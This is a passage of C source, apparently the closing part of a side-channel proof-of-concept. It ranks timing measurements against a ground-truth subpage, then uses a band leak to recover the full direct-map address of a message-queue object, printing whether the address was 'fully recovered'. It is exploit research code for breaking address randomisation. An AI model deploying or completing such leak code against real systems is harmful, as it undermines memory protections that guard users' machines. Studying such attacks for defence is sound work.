            qsort(srt, NUM_SUBPAGES, sizeof(double), cmp_double);
            double med = srt[NUM_SUBPAGES / 2], dgt = prof[gt_sub_d];
            double devgt = dgt - med < 0 ? med - dgt : dgt - med;
            int rmin = 0, rmax = 0, rdev = 0;   // 0 = best (target ranks 1st by that metric)
            for (unsigned s = 0; s < NUM_SUBPAGES; s++) {
                if (prof[s] < dgt) rmin++;
                if (prof[s] > dgt) rmax++;
                double dv = prof[s] - med < 0 ? med - prof[s] : prof[s] - med;
                if (dv > devgt) rdev++;
            }
            fprintf(stderr, "phase2-dbg gt_sub=0x%03x d=%.1f med=%.1f | rank_min=%d rank_max=%d rank_dev=%d /512 | chosen=0x%03x %s\n",
                    gt_sub_d, dgt, med, rmin, rmax, rdev, sub, sub == (int)gt_sub_d ? "OK" : "MISS");
        }
    }
    free(prof);

    report_results(num_candidates, candidate_slots, candidate_subpages,
                   d0, d1, dpm_base, msg0_addr, control_addr, msg0_pagesize);

    // ── Upper-bits (band) leak → full address recovery ──
    if (num_candidates >= 1) {
        unsigned long lo = ((unsigned long)candidate_slots[0] << 21)
                         | ((unsigned long)candidate_subpages[0] << 12);   // way-pred VA[31:12]
        int band = leak_band(q0, lo);
        if (band >= 0) {
            unsigned long full   = DMAP_BASE + (unsigned long)band * BAND_GB4 + lo;
            unsigned long gt_full = msg0_addr & ~0xFFFUL;
            printf("=> FULL-ADDR leak: band=%d  full_page=0x%012lx  (GT=0x%012lx)  %s\n",
                   band, full, gt_full, full == gt_full ? "✓ fully recovered" : "✗");
        }
    }

    cleanup_queues();
    return 0;
}
